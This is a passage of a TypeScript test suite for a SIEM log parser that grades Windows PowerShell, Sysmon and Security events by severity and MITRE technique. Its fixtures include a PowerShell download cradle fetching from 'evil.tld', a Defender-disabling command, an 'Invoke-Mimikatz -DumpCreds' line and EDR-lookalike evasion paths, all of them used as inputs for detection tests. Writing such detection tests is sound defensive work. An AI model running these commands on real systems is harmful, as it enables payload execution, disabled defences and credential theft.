    expect(e.mitreTechniques).toContain("T1003");
    expect(e.mitreTechniques).toContain("T1059.001");
  });

  it("grades a tradecraft rule inside a script block with that rule's own technique", () => {
    const e = graded("Set-MpPreference -DisableRealtimeMonitoring $true");
    expect(e.severity).toBe("High");
    expect(e.mitreTechniques).toContain("T1562.001");
  });

  // Discovery is tagged, never promoted on its own — the same call the process branch makes. It
  // earns its keep on a block that ALSO matched a cradle: that event is Medium and names both.
  it("tags discovery run from a script block without promoting severity on its own", () => {
    const e = graded("Get-ADUser -Filter * ; whoami /all ; net group 'Domain Admins' /domain");
    expect(e.severity).toBe("Info");
    expect(e.mitreTechniques.length).toBeGreaterThan(0);
    expect(e.mitreTechniques).not.toContain("T1059.001");
  });
});

// 4103 is the OTHER PowerShell diary: 4104 records the script text (ScriptBlockText), 4103 records
// the command as it actually ran (Payload). Payload was read by nothing — not rendered, not keyed,
// not graded — so every 4103 on one host shared a description, collapsed into a single row by
// aggregation, and sat at Info where the AI never sees it.
describe("PowerShell module/pipeline logging (EID 4103)", () => {
  const pipeline = (payload: string, host = "WKSTN-1") => ({
    "@timestamp": "2026-08-26T13:50:08.000Z",
    log_name: "Microsoft-Windows-PowerShell/Operational",
    computer_name: host,
    event_id: 4103,
    event_data: {
      ContextInfo: "Severity = Informational\r\n Host Name = ConsoleHost\r\n User = CORP\\jsmith",
      Payload: payload,
    },
  });

  it("renders the command that ran", () => {
    const r = parseSiemExport(elastic(pipeline('CommandInvocation(Get-Process): "Get-Process"')));
    expect(r.events[0].description).toContain("Get-Process");
  });

  it("keeps two different commands on one host as two events", () => {
    const r = parseSiemExport(
      elastic(
        pipeline('CommandInvocation(Get-Process): "Get-Process"'),
        pipeline('CommandInvocation(Get-Service): "Get-Service"'),
      ),
    );
    expect(r.events).toHaveLength(2);
  });

  it("leaves an ordinary pipeline record at Info, tagged with what it did", () => {
    const r = parseSiemExport(elastic(pipeline('CommandInvocation(Get-Process): "Get-Process"')));
    expect(r.events[0].severity).toBe("Info");
    // Process discovery is TAGGED, never promoted (#1531) — and Info never reaches the forensic
    // timeline, so the id describes the row without putting it in front of the model.
    expect(r.events[0].mitreTechniques).toEqual(["T1057"]);
  });

  it("grades a download cradle in the payload the same way it grades a script block", () => {
    const r = parseSiemExport(
      elastic(
        pipeline(
          'CommandInvocation(Invoke-Expression): "Invoke-Expression"\nParameterBinding: value="IEX (New-Object Net.WebClient).DownloadString(\'http://evil.tld/a.ps1\')"',
        ),
      ),
    );
    expect(r.events[0].severity).toBe("Medium");
    expect(r.events[0].mitreTechniques).toContain("T1059.001");
  });

  it("scrapes indicators out of the payload", () => {
    const r = parseSiemExport(
      elastic(pipeline('ParameterBinding: name="Uri"; value="http://evil.tld/a.ps1"')),
    );
    expect(r.iocs.map((i) => `${i.type}:${i.value}`)).toContain("url:http://evil.tld/a.ps1");
  });
});

// A scheduled task, a service, a new account and a group change are the four things every IT
// department does all day and every attacker does once. Grading all four an unconditional High made
// the deterministic backfill mint a confidence-100 finding for each — so a fleet running Chrome and
// Edge auto-updaters produced a stream of "persistence" findings with nothing behind them. Medium is
// the honest default: still in the forensic timeline, still visible, but no longer auto-promoted to
// a finding. High is now something the payload has to earn.
describe("persistence and account events — High is earned, not assumed", () => {
  const win = (eid: number, data: Record<string, string>, channel = "Security", message = "") => ({
    "@timestamp": "2026-08-26T13:50:08.000Z",
    log_name: channel,
    computer_name: "H1",
    event_id: eid,
    ...(message ? { message } : {}),
    event_data: data,
  });
  const sev = (rec: object) => parseSiemExport(elastic(rec)).events[0].severity;

  it("leaves a routine updater service install at Medium", () => {
    expect(
      sev(
        win(
          7045,
          {
            ServiceName: "gupdate",
            ImagePath: "C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe /svc",
          },
          "System",
        ),
      ),
    ).toBe("Medium");
  });

  it("still grades a service installed from a staging path High", () => {
    expect(
      sev(win(7045, { ServiceName: "EvilSvc", ImagePath: "C:\\Windows\\Temp\\evil.exe" }, "System")),
    ).toBe("High");
  });

  it("still grades a PsExec service install High", () => {
    expect(
      sev(win(7045, { ServiceName: "PSEXESVC", ImagePath: "%SystemRoot%\\PSEXESVC.exe" }, "System")),
    ).toBe("High");
  });

  it("still grades the Security-log spelling of a suspicious service install High", () => {
    expect(sev(win(4697, { ServiceName: "EvilSvc", ServiceFileName: "C:\\Users\\Public\\p.exe" }))).toBe(
      "High",
    );
  });

  it("leaves a routine scheduled task at Medium", () => {
    expect(
      sev(
        win(
          4698,
          { TaskName: "\\Microsoft\\Windows\\UpdateOrchestrator\\Reboot" },
          "Security",
          "A scheduled task was created.\n\nTask Name: \\Microsoft\\Windows\\UpdateOrchestrator\\Reboot\nCommand: %systemroot%\\system32\\usoclient.exe",
        ),
      ),
    ).toBe("Medium");
  });

  it("grades a scheduled task whose action runs from AppData High", () => {
    expect(
      sev(
        win(
          4698,
          { TaskName: "\\MicrosoftEdgeUpdateCore" },
          "Security",
          "A scheduled task was created.\n\nTask Name: \\MicrosoftEdgeUpdateCore\nCommand: rundll32.exe C:\\Users\\jsmith\\AppData\\Roaming\\update.dll,Start",
        ),
      ),
    ).toBe("High");
  });

  it("leaves account creation and an ordinary group add at Medium", () => {
    expect(sev(win(4720, { TargetUserName: "svc_backup" }))).toBe("Medium");
    expect(sev(win(4732, { TargetUserName: "Users", MemberName: "CN=svc_backup" }))).toBe("Medium");
  });

  // #1956: a new account or group member named like a built-in account is how an attacker hides a
  // backdoor admin in plain sight. The name alone is the signal, so the group need not be privileged.
  it("grades a look-alike of a built-in account High and names both accounts", () => {
    const desc = (rec: object) => parseSiemExport(elastic(rec)).events[0].description;
    const created = win(4720, { TargetUserName: "administratr" });
    expect(sev(created)).toBe("High");
    expect(desc(created)).toContain('[look-alike of built-in account "administrator"]');
    const added = win(4728, {
      TargetUserName: "Domain Admins",
      MemberName: "CN=administratr,CN=Users,DC=example,DC=com",
    });
    expect(sev(added)).toBe("High");
    expect(desc(added)).toContain('[look-alike of built-in account "administrator"]');
    const toUsers = win(4732, {
      TargetUserName: "Users",
      MemberName: "CN=administratr,CN=Users,DC=example,DC=com",
    });
    expect(sev(toUsers)).toBe("High");
    expect(desc(toUsers)).toContain("look-alike of");
    expect(desc(win(4728, { TargetUserName: "Domain Admins", MemberName: "CN=jsmith" }))).not.toContain(
      "look-alike",
    );
    expect(desc(win(4720, { TargetUserName: "Administrateur" }))).not.toContain("look-alike");
  });

  it("grades an add to a privileged group High", () => {
    expect(sev(win(4728, { TargetUserName: "Domain Admins", MemberName: "CN=jsmith" }))).toBe("High");
    expect(sev(win(4732, { TargetUserName: "Administrators", MemberName: "CN=jsmith" }))).toBe("High");
  });

  // AD localises built-in group names at domain creation, so TargetUserName on a French or German
  // domain is never the English string PRIVILEGED_GROUP looks for — and a group add is the one
  // event where a miss costs a High, and with it the deterministic finding backfill. TargetSid does
  // not localise.
  it("grades a localized privileged group add High from the group SID", () => {
    expect(
      sev(
        win(4728, {
          TargetUserName: "Admins du domaine",
          TargetSid: "S-1-5-21-1004336348-1177238915-682003330-512",
          MemberName: "CN=jsmith",
        }),
      ),
    ).toBe("High");
    expect(
      sev(
        win(4732, {
          TargetUserName: "Administratoren",
          TargetSid: "S-1-5-32-544",
          MemberName: "CN=jsmith",
        }),
      ),
    ).toBe("High");
  });

  // The SID check must not widen the net: Domain Users (-513) and Builtin\Users (-545) are where
  // every routine account provisioning lands, so matching them would turn day-to-day user admin
  // into a case full of High findings.
  it("leaves a localized NON-privileged group add at Medium", () => {
    expect(
      sev(
        win(4728, {
          TargetUserName: "Utilisateurs du domaine",
          TargetSid: "S-1-5-21-1004336348-1177238915-682003330-513",
          MemberName: "CN=jsmith",
        }),
      ),
    ).toBe("Medium");
    expect(
      sev(
        win(4732, {
          TargetUserName: "Benutzer",
          TargetSid: "S-1-5-32-545",
          MemberName: "CN=jsmith",
        }),
      ),
    ).toBe("Medium");
  });

  // The two DC groups whose English names already earn High through the "domain controllers" name
  // match, so the SID list has to cover them too or localisation quietly downgrades them: Enterprise
  // Read-only Domain Controllers (498, universal -> 4756) and Cloneable Domain Controllers (522,
  // global -> 4728).
  it("grades the localized domain-controller groups High from the group SID", () => {
    expect(
      sev(
        win(4756, {
          TargetUserName: "Contrôleurs de domaine en lecture seule d'entreprise",
          TargetSid: "S-1-5-21-1004336348-1177238915-682003330-498",
          MemberName: "CN=RODC01",
        }),
      ),
    ).toBe("High");
    expect(
      sev(
        win(4728, {
          TargetUserName: "Klonbare Domänencontroller",
          TargetSid: "S-1-5-21-1004336348-1177238915-682003330-522",
          MemberName: "CN=DC02",
        }),
      ),
    ).toBe("High");
  });

  // DnsAdmins is created by the DNS Server role with a variable domain RID, not a well-known one,
  // so the SID says nothing and only the name identifies it. Replacing the name check with SIDs
  // would silently drop a known escalation path — hence both, not either.
  it("keeps the name check for a privileged group that has no well-known SID", () => {
    expect(
      sev(
        win(4732, {
          TargetUserName: "DnsAdmins",
          TargetSid: "S-1-5-21-1004336348-1177238915-682003330-1101",
          MemberName: "CN=jsmith",
        }),
      ),
    ).toBe("High");
  });
});

// Defender was the only security product on the benign-actor lists, so on a CrowdStrike or
// SentinelOne estate the highest-volume telemetry in the case — every agent reading LSASS, every
// agent injecting an inspection thread — was graded credential access and process injection.
describe("third-party EDR agents as benign actors", () => {
  const sysmon = (eid: number, data: Record<string, string>) => ({
    "@timestamp": "2026-08-26T13:50:08.000Z",
    log_name: "Microsoft-Windows-Sysmon/Operational",
    computer_name: "H1",
    event_id: eid,
    event_data: data,
  });
  const lsass = (src: string) =>
    parseSiemExport(
      elastic(sysmon(10, { SourceImage: src, TargetImage: "C:\\Windows\\System32\\lsass.exe" })),
    ).events[0];

  it("treats a CrowdStrike agent reading LSASS from its own directory as routine", () => {
    const e = lsass("C:\\Program Files\\CrowdStrike\\CSFalconService.exe");
    expect(e.severity).toBe("Low");
    expect(e.mitreTechniques).not.toContain("T1003.001");
  });

  it("treats a SentinelOne CreateRemoteThread from its own directory as routine", () => {
    const e = parseSiemExport(
      elastic(
        sysmon(8, {
          SourceImage: "C:\\Program Files\\SentinelOne\\Sentinel Agent 23.1\\SentinelAgent.exe",
          TargetImage: "C:\\Windows\\explorer.exe",
        }),
      ),
    ).events[0];
    expect(e.severity).toBe("Low");
    expect(e.mitreTechniques).not.toContain("T1055");
  });

  // The name is not the evidence — the install directory is.
  it("still grades a dumper wearing an EDR agent's name High", () => {
    expect(lsass("C:\\Windows\\System32\\CSFalconService.exe").severity).toBe("High");
    expect(lsass("C:\\Users\\Public\\SentinelAgent.exe").severity).toBe("High");
  });

  // ...and neither is the directory NAME. An attacker can make a folder called CrowdStrike anywhere;
  // what they cannot do is write into Program Files or System32 without already owning the box. A
  // vendor match that only checked for '\\CrowdStrike\\' anywhere in the path handed out a Low grade
  // to any payload staged in a folder of that name — the exact evasion the name check exists to stop.
  it("rejects an EDR lookalike in a vendor-named folder the attacker created", () => {
    expect(lsass("C:\\Users\\Public\\CrowdStrike\\CSFalconService.exe").severity).toBe("High");
    expect(lsass("C:\\Windows\\Temp\\SentinelOne\\SentinelAgent.exe").severity).toBe("High");
    expect(lsass("C:\\Users\\bob\\Downloads\\Tanium\\TaniumClient.exe").severity).toBe("High");
  });

  // The guard is only worth having if it still clears the real thing. One canonical install path per
  // vendor family, plus the two carve-outs that are easy to break: Defender lives under ProgramData
  // (SUSP_PATH exempts exactly that directory) and CrowdStrike ships a copy under System32\\drivers.
  it.each([
    "C:\\Program Files\\CrowdStrike\\CSFalconService.exe",
    "C:\\Windows\\System32\\drivers\\CrowdStrike\\CSFalconService.exe",
    "C:\\Program Files\\SentinelOne\\Sentinel Agent 23.1.4\\SentinelAgent.exe",
    "C:\\Program Files (x86)\\Sophos\\Sophos Endpoint Agent\\SophosEDR.exe",
    "C:\\Program Files (x86)\\Tanium\\Tanium Client\\TaniumClient.exe",
    "C:\\Program Files\\Confer\\repmgr.exe",
    "C:\\Program Files\\Palo Alto Networks\\Traps\\cyserver.exe",
    "C:\\Program Files\\McAfee\\Agent\\masvc.exe",
    "C:\\Program Files\\Elastic\\Agent\\elastic-agent.exe",
    "C:\\Program Files\\Qualys\\QualysAgent\\QualysAgent.exe",
    "C:\\Program Files (x86)\\Symantec\\Symantec Endpoint Protection\\ccSvcHst.exe",
    "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe",
  ])("clears %s reading LSASS", (image) => {
    expect(lsass(image).severity).toBe("Low");
  });

  it("rejects an EDR lookalike run from outside any install root", () => {
    const e = parseSiemExport(
      elastic(
        sysmon(8, {
          SourceImage: "D:\\staging\\SentinelOne\\SentinelAgent.exe",
          TargetImage: "C:\\Windows\\explorer.exe",
        }),
      ),
    ).events[0];
    expect(e.severity).toBe("High");
    expect(e.mitreTechniques).toContain("T1055");
  });
});

// `Payload` is a GENERIC event_data field — PowerShell 4103 uses it for the invoked command, but any
// provider may use it for anything. Grading it as PowerShell wherever it appears would tag an
// unrelated Application event T1059.001 for containing a string like IEX.
describe("script-block grading is scoped to PowerShell records", () => {
  it("does not grade a non-PowerShell provider's Payload field as PowerShell", () => {
    const e = parseSiemExport(
      elastic({
        "@timestamp": "2026-08-26T13:50:08.000Z",
        log_name: "Application",
        computer_name: "H1",
        event_id: 1000,
        event_data: {
          Payload: "IEX (New-Object Net.WebClient).DownloadString('http://evil.tld/a.ps1')",
        },
      }),
    ).events[0];
    expect(e.severity).toBe("Info");
    expect(e.mitreTechniques).not.toContain("T1059.001");
  });

  // ScriptBlockText stays unconditional: the field name is unambiguous, and #652 turns on every
  // shape that reaches a parsed 4104 — Sigma and DetectRaptor rows included — being graded here.
  it("still grades a ScriptBlockText carried on an unusual channel", () => {
    const e = parseSiemExport(
      elastic({
        "@timestamp": "2026-08-26T13:50:08.000Z",
        log_name: "Sigma",
        computer_name: "H1",
        event_id: 4104,
        event_data: { ScriptBlockText: "Invoke-Mimikatz -DumpCreds" },
      }),
    ).events[0];
    expect(e.severity).toBe("High");
  });
});

// #932 item 3 — Sysmon Event 15 (FileCreateStreamHash): what the stream is decides, on this
// surface as on the MFT ones. The `Hash` field is the HOST file's hash, never the stream's.
describe("parseSiemExport — Sysmon 15 alternate data streams", () => {
  const ev15 = (targetFilename: string, over: Record<string, unknown> = {}) => ({
    "@timestamp": "2024-03-12T17:00:21.000Z",
    log_name: "Microsoft-Windows-Sysmon/Operational",
    computer_name: "FS-01",
    event_id: 15,
    level: "Information",
    event_data: {
      UtcTime: "2024-03-12 17:00:21.000",
      Image: "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
      TargetFilename: targetFilename,
      CreationUtcTime: "2024-03-12 17:00:20.000",
      Hash: "SHA256=" + "a".repeat(64),
      User: "FS-01\\bob",
      ...over,
    },
  });

  it("a browser's Zone.Identifier is a download mark — Info, no technique, the zone and url in words", () => {
    const r = parseSiemExport(
      elastic(
        ev15("C:\\Users\\bob\\Downloads\\report.pdf:Zone.Identifier", {
          Contents: "[ZoneTransfer]  ZoneId=3  HostUrl=https://files.example.invalid/report.pdf",
        }),
      ),
    );
    const e = r.events[0];
    expect(e.severity).toBe("Info");
    expect(e.mitreTechniques).toEqual([]);
    expect(e.description).toContain("Alternate data stream created (EID 15)");
    expect(e.description).toContain(
      'alternate data stream "Zone.Identifier" on report.pdf — downloaded from the Internet zone (https://files.example.invalid/report.pdf) — download provenance, not execution',
    );
  });

  it("a stream with a code-like name, or executable contents under any name, is Medium + T1564.004", () => {
    const named = parseSiemExport(elastic(ev15("C:\\Users\\bob\\Documents\\notes.txt:payload.dll")))
      .events[0];
    expect(named.severity).toBe("Medium");
    expect(named.mitreTechniques).toEqual(["T1564.004"]);
    expect(named.description).toContain(
      'alternate data stream "payload.dll" on notes.txt — named stream with a code-like name',
    );
    const mz = parseSiemExport(
      elastic(ev15("C:\\Users\\bob\\Documents\\notes.txt:SmartScreen", { Contents: "MZ\u0090\u0000\u0003" })),
    ).events[0];
    expect(mz.severity).toBe("Medium");
    expect(mz.description).toContain("executable content (starts with MZ)");
  });

  it("the Hash is the host file's: the row's path and hash are the host file's, never the stream's, never the writer's", () => {
    const r = parseSiemExport(elastic(ev15("C:\\Users\\bob\\Documents\\notes.txt:payload.dll")));
    const e = r.events[0];
    expect(e.path).toBe("C:\\Users\\bob\\Documents\\notes.txt");
    expect(e.sha256).toBe("a".repeat(64));
    expect(r.iocs.some((i) => i.type === "hash" && i.value === "a".repeat(64))).toBe(true);
    // The stream-qualified path is still named as the file the record is about.
    expect(r.iocs.some((i) => i.type === "file" && i.value.endsWith(":payload.dll"))).toBe(true);
  });

  it("two streams on a long host path, and one stream re-created on a replaced host file, are distinct rows", () => {
    const deep = `C:\\${"d".repeat(200)}\\notes.txt`;
    const r = parseSiemExport(
      elastic(
        ev15(`${deep}:a.dll`),
        ev15(`${deep}:b.dll`),
        ev15("C:\\Users\\bob\\x.txt:s.dll", { Hash: "SHA256=" + "b".repeat(64) }),
        ev15("C:\\Users\\bob\\x.txt:s.dll", { Hash: "SHA256=" + "c".repeat(64) }),
      ),
    );
    expect(r.events).toHaveLength(4);
    expect(new Set(r.events.map((e) => e.aggKey)).size).toBe(4);
  });
});

// #932 item 9 — Sysmon 10 / 8 / 25 through the Windows mapper: what the record establishes, the
// identities kept for the join, and the canonical process events they become.
describe("parseSiemExport — process access, remote threads and tampering (Sysmon 10/8/25)", () => {
  const sysmon = (eventId: number, ed: Record<string, string>, recordId = "5001") => ({
    "@timestamp": "2024-03-12T17:00:21.000Z",
    log_name: "Microsoft-Windows-Sysmon/Operational",
    computer_name: "WS-01",
    event_id: eventId,
    EventRecordID: recordId,
    level: "Information",
    event_data: { UtcTime: "2024-03-12 17:00:21.000", ...ed },
  });
  const G1 = "{11111111-1111-1111-1111-111111111111}";
  const G2 = "{22222222-2222-2222-2222-222222222222}";
  const pair = (source: string, target: string) => ({
    SourceProcessGuid: G1,
    SourceProcessId: "1001",
    SourceImage: source,
    TargetProcessGuid: G2,
    TargetProcessId: "612",
    TargetImage: target,
  });

  it("a ProcessAccess on a non-lsass target carries no T1003; the words say the rights; the envelope is a process event with both processes", () => {
    const r = parseSiemExport(
      elastic(
        sysmon(10, {
          ...pair("C:\\Windows\\explorer.exe", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"),
          GrantedAccess: "0x1000",
        }),
      ),
    );
    const e = r.events[0];
    expect(e.severity).toBe("Info");
    expect(e.mitreTechniques).toEqual([]);
    expect(e.description).toContain(
      "opens chrome.exe with QUERY_LIMITED_INFORMATION (0x1000) from explorer.exe",
    );
    expect(e.canonical?.event).toMatchObject({ category: "process", type: "access" });
    expect(e.canonical?.subject).toEqual({
      kind: "process",
      id: "11111111-1111-1111-1111-111111111111",
      name: "explorer.exe",
      pid: 1001,
    });
    expect(e.canonical?.object).toEqual({
      kind: "process",
      id: "22222222-2222-2222-2222-222222222222",
      name: "chrome.exe",
      pid: 612,
    });
    expect(e.canonical?.process).toMatchObject({ pid: 612, name: "chrome.exe" });
    expect(e.canonical?.fieldProvenance["subject.pid"]).toMatchObject({ rawFields: ["SourceProcessId"] });
    expect(e.canonical?.fieldProvenance["object.id"]).toMatchObject({ rawFields: ["TargetProcessGuid"] });
    // The event's process is the TARGET, and its provenance says so — never the source's fields.
    expect(e.canonical?.fieldProvenance["process.name"]).toMatchObject({
      origin: "raw",
      rawFields: ["TargetImage"],
    });
    expect(e.canonical?.fieldProvenance["process.pid"]).toMatchObject({
      origin: "raw",
      rawFields: ["TargetProcessId"],
    });
    expect(e.canonical?.fieldProvenance["process.executable"]).toMatchObject({ rawFields: ["TargetImage"] });
    expect(canonicalConformanceIssues(e.canonical)).toEqual([]);
    expect(e.aggKey).toContain(
      "|access:query_limited_information|src:11111111-1111-1111-1111-111111111111|dst:22222222-2222-2222-2222-222222222222|0",
    );
  });

  it("a write-capable handle from a user path is Medium with no technique; the same rights on lsass are High + T1003.001", () => {
    const r = parseSiemExport(
      elastic(
        sysmon(10, {
          ...pair("C:\\Users\\bob\\tool.exe", "C:\\Windows\\explorer.exe"),
          GrantedAccess: "0x3A",
        }),
        sysmon(
          10,
          {
            ...pair("C:\\Users\\bob\\tool.exe", "C:\\Windows\\System32\\lsass.exe"),
            TargetProcessGuid: "{44444444-4444-4444-4444-444444444444}", // another process, another GUID
            GrantedAccess: "0x3A",
          },
          "5002",
        ),
      ),
    );
    const w = r.events.find((e) => e.description.includes("opens explorer.exe"))!;
    expect(w.severity).toBe("Medium");
    expect(w.mitreTechniques).toEqual([]);
    expect(w.description).toContain("write-capable handle");
    const l = r.events.find((e) => e.description.includes("opens lsass.exe"))!;
    expect(l.severity).toBe("High");
    expect(l.mitreTechniques).toEqual(["T1003.001"]);
  });

  it("a remote thread reads its start: an unbacked start is High + T1055; the envelope is a process event of type remote_thread", () => {
    const r = parseSiemExport(
      elastic(
        sysmon(8, {
          ...pair("C:\\Users\\bob\\tool.exe", "C:\\Windows\\explorer.exe"),
          StartAddress: "0x1A2B3C",
          StartModule: "-",
          StartFunction: "-",
        }),
      ),
    );
    const e = r.events[0];
    expect(e.severity).toBe("High");
    expect(e.mitreTechniques).toEqual(["T1055"]);
    expect(e.description).toContain(
      "creates a thread in explorer.exe from tool.exe starting at 0x1A2B3C — outside any module",
    );
    expect(e.canonical?.event).toMatchObject({ category: "process", type: "remote_thread" });
    expect(e.canonical?.object).toMatchObject({ kind: "process", name: "explorer.exe", pid: 612 });
    expect(e.canonical?.process).toMatchObject({
      pid: 612,
      name: "explorer.exe",
      executable: "C:\\Windows\\explorer.exe",
    });
    expect(canonicalConformanceIssues(e.canonical)).toEqual([]);
    expect(e.aggKey).toContain("|thread:0x1a2b3c|src:");
  });

  it("a tampering record keeps the sensor's verdict and becomes a process event of type tamper keyed on the process", () => {
    const r = parseSiemExport(
      elastic(
        sysmon(25, {
          ProcessGuid: G1,
          ProcessId: "4400",
          Image: "C:\\Users\\bob\\AppData\\Local\\Temp\\svchost.exe",
          Type: "Image is replaced",
        }),
      ),
    );
    const e = r.events[0];
    expect(e.severity).toBe("High");
    expect(e.mitreTechniques).toEqual(["T1055.012"]);
    expect(e.description).toContain("svchost.exe: Image is replaced");
    expect(e.canonical?.event).toMatchObject({ category: "process", type: "tamper" });
    expect(e.canonical?.object).toEqual({
      kind: "process",
      id: "11111111-1111-1111-1111-111111111111",
      name: "svchost.exe",
      pid: 4400,
    });
    expect(e.canonical?.process).toMatchObject({ pid: 4400, name: "svchost.exe" });
    expect(canonicalConformanceIssues(e.canonical)).toEqual([]);
    expect(e.aggKey).toContain("|tamper:image is replaced|proc:11111111-1111-1111-1111-111111111111");
  });

  it("one process relation keys on its GUIDs, not on how a feed spelled the image", () => {
    const full = sysmon(
      10,
      { ...pair("C:\\Windows\\System32\\svchost.exe", "C:\\Windows\\explorer.exe"), GrantedAccess: "0x1010" },
      "1",
    );
    const bare = sysmon(
      10,
      { ...pair("svchost.exe", "C:\\Windows\\explorer.exe"), GrantedAccess: "0x1010" },
      "2",
    );
    const r = parseSiemExport(elastic(full, bare));
    expect(r.events).toHaveLength(1);
    expect(r.events[0].count).toBe(2);
  });

  it("two instances of one image (different GUIDs) are two rows; GUID-less records with reused pids are two rows and say so", () => {
    const a = sysmon(
      10,
      { ...pair("C:\\Users\\bob\\tool.exe", "C:\\Windows\\explorer.exe"), GrantedAccess: "0x1010" },
      "1",
    );
    const b = sysmon(
      10,
      {
        ...pair("C:\\Users\\bob\\tool.exe", "C:\\Windows\\explorer.exe"),
        SourceProcessGuid: "{33333333-3333-3333-3333-333333333333}",
        GrantedAccess: "0x1010",
      },
      "2",
    );
    expect(parseSiemExport(elastic(a, b)).events).toHaveLength(2);
    const noGuid = (recordId: string) =>
      sysmon(
        10,
        {
          SourceProcessId: "1001",
          SourceImage: "C:\\Users\\bob\\tool.exe",
          TargetProcessId: "612",
          TargetImage: "C:\\Windows\\explorer.exe",
          GrantedAccess: "0x1010",
        },
        recordId,
      );
    const r = parseSiemExport(elastic(noGuid("7"), noGuid("8")));
    expect(r.events).toHaveLength(2);
    expect(r.events[0].description).toContain("process GUIDs not in this record");
    expect(r.events[0].canonical?.subject).toMatchObject({ kind: "process", id: "pid:1001", pid: 1001 });
  });
});

// Sysmon file events name the FILE they are about (found while building #969): before this, a
// FileCreate (11) row's `path` was the creating process's image, so a search for the created file
// by path missed the row and the envelope said `other/event` with the wrong file.
describe("Sysmon file events (11 / 23 / 26) key the target file, not the creating process", () => {
  const row = (event_id: number, extra: Record<string, string> = {}) => ({
    "@timestamp": "2026-06-01T01:00:00Z",
    log_name: "Microsoft-Windows-Sysmon/Operational",
    computer_name: "WS-042",
    event_id,
    event_data: {
      Image: "C:\\Windows\\explorer.exe",
      TargetFilename: "C:\\Users\\a\\Downloads\\evil.exe",
      ProcessGuid: "{9d7f1b1e-0000-0000-0000-000000000001}",
      ...extra,
    },
  });
  it("a FileCreate's path is the created file; the envelope is file/create with the creating process beside it", () => {
    const e = parseSiemExport(elastic(row(11))).events[0];
    expect(e.path).toBe("C:\\Users\\a\\Downloads\\evil.exe");
    expect(e.canonical?.event).toMatchObject({ category: "file", type: "create" });
    expect(e.canonical?.file?.path).toBe("C:\\Users\\a\\Downloads\\evil.exe");
    expect(e.canonical?.process?.executable).toBe("C:\\Windows\\explorer.exe");
    expect(e.canonical?.process?.id).toBeDefined();
    // Both files stay IOCs, as before.
    const r = parseSiemExport(elastic(row(11)));
    expect(
      r.iocs
        .filter((i) => i.type === "file")
        .map((i) => i.value)
        .sort(),
    ).toEqual(["C:\\Users\\a\\Downloads\\evil.exe", "C:\\Windows\\explorer.exe"]);
  });
  it("a row with no TargetFilename (or '-') names no file: the Image never stands in for it", () => {
    for (const extra of [{ TargetFilename: "" }, { TargetFilename: "-" }]) {
      const e = parseSiemExport(elastic(row(11, extra))).events[0];
      expect(e.path, JSON.stringify(extra)).toBeUndefined();
      expect(e.canonical?.file?.path).toBeUndefined();
      expect(e.canonical?.process?.executable).toBe("C:\\Windows\\explorer.exe");
      expect(e.canonical?.event).toMatchObject({ category: "file", type: "create" });
    }
    expect(parseSiemExport(elastic(row(11))).events[0].canonical?.producer.mappingVersion).toBe(
      "windows-event-v3",
    );
  });
  it("a FileDelete (23 / 26) is file/delete on the deleted file; a process-create row is unchanged", () => {
    for (const eid of [23, 26]) {
      const e = parseSiemExport(elastic(row(eid))).events[0];
      expect(e.path, `EID ${eid}`).toBe("C:\\Users\\a\\Downloads\\evil.exe");
      expect(e.canonical?.event, `EID ${eid}`).toMatchObject({ category: "file", type: "delete" });
    }
    const proc = parseSiemExport(elastic(SYSMON_PROC)).events[0];
    expect(proc.canonical?.event).toMatchObject({ category: "process", type: "start" });
    expect(proc.path?.toLowerCase()).toContain("taskeng.exe");
  });
});

// #3096: a 4648 is recorded on the SOURCE host and its IpAddress is the address of the TARGET
// server, so it is a destination address, never an edge-observed source.
describe("mapWindows — network address direction per event ID (#3096)", () => {
  const sec = (event_id: number, event_data: Record<string, string>) => ({
    "@timestamp": "2026-06-01T12:00:00Z",
    log_name: "Security",
    computer_name: "HOST-SRC",
    event_id,
    level: "Information",
    event_data,
  });
  const prov = (e: SiemEvent) => e.canonical?.fieldProvenance ?? {};

  it("stores a 4648's IpAddress as the destination address, never the source", () => {
    const data = {
      SubjectUserName: "jdoe",
      TargetUserName: "svc",
      TargetServerName: "HOST-DST",
      IpAddress: "10.0.0.9",
    };
    const e = parseSiemExport(elastic(sec(4648, data))).events[0];
    expect(e.canonical?.network?.source).toBeUndefined();
    expect(e.canonical?.network?.destination?.address).toBe("10.0.0.9");
    expect(prov(e)["network.destination.address"]?.rawFields).toContain("EventData.IpAddress");
    expect(prov(e)["network.source.address"]).toBeUndefined();
  });

  it("stores a 4648's TargetServerName as the destination host and names it in the description (#3091)", () => {
    const data = {
      SubjectUserName: "jdoe",
      TargetUserName: "svc",
      TargetDomainName: "CORP",
      TargetServerName: "HOST-DST",
      IpAddress: "10.0.0.9",
    };
    const e = parseSiemExport(elastic(sec(4648, data))).events[0];
    expect(e.canonical?.network?.destination).toEqual({ address: "10.0.0.9", hostname: "HOST-DST" });
    expect(prov(e)["network.destination.hostname"]?.rawFields).toEqual(["EventData.TargetServerName"]);
    expect(e.description).toContain("TargetServerName=HOST-DST");
  });

  it("does not store a 4648 to localhost or to its own computer as a destination host (#3091)", () => {
    for (const target of ["localhost", "HOST-SRC", "-"]) {
      const data = { SubjectUserName: "HOST-SRC$", TargetUserName: "UMFD-0", TargetServerName: target };
      const e = parseSiemExport(elastic(sec(4648, data))).events[0];
      expect(e.canonical?.network?.destination?.hostname).toBeUndefined();
      expect(prov(e)["network.destination.hostname"]).toBeUndefined();
    }
  });

  it("keeps two 4648s to different servers as two events (#3091)", () => {
    const one = { SubjectUserName: "jdoe", TargetUserName: "svc", TargetServerName: "HOST-A" };
    const two = { ...one, TargetServerName: "HOST-B" };
    const r = parseSiemExport(elastic(sec(4648, one), sec(4648, two)));
    expect(r.events.map((e) => e.canonical?.network?.destination?.hostname).sort()).toEqual([
      "HOST-A",
      "HOST-B",
    ]);
  });

  it("keeps a 4624's IpAddress as the edge-observed source address", () => {
    const data = { TargetUserName: "svc", LogonType: "3", IpAddress: "10.0.0.9" };
    const e = parseSiemExport(elastic(sec(4624, data))).events[0];
    expect(e.canonical?.network?.source).toEqual({ address: "10.0.0.9", provenance: "edge-observed" });
    expect(e.canonical?.network?.destination).toBeUndefined();
    expect(prov(e)["network.source.address"]?.rawFields).toEqual([
      "EventData.IpAddress",
      "EventData.SourceIp",
    ]);
  });

  it("keeps a 5156's SourceAddress/DestAddress mapping (#1211/#1213)", () => {
    const data = { SourceAddress: "10.0.0.5", DestAddress: "10.0.0.6", DestPort: "445" };
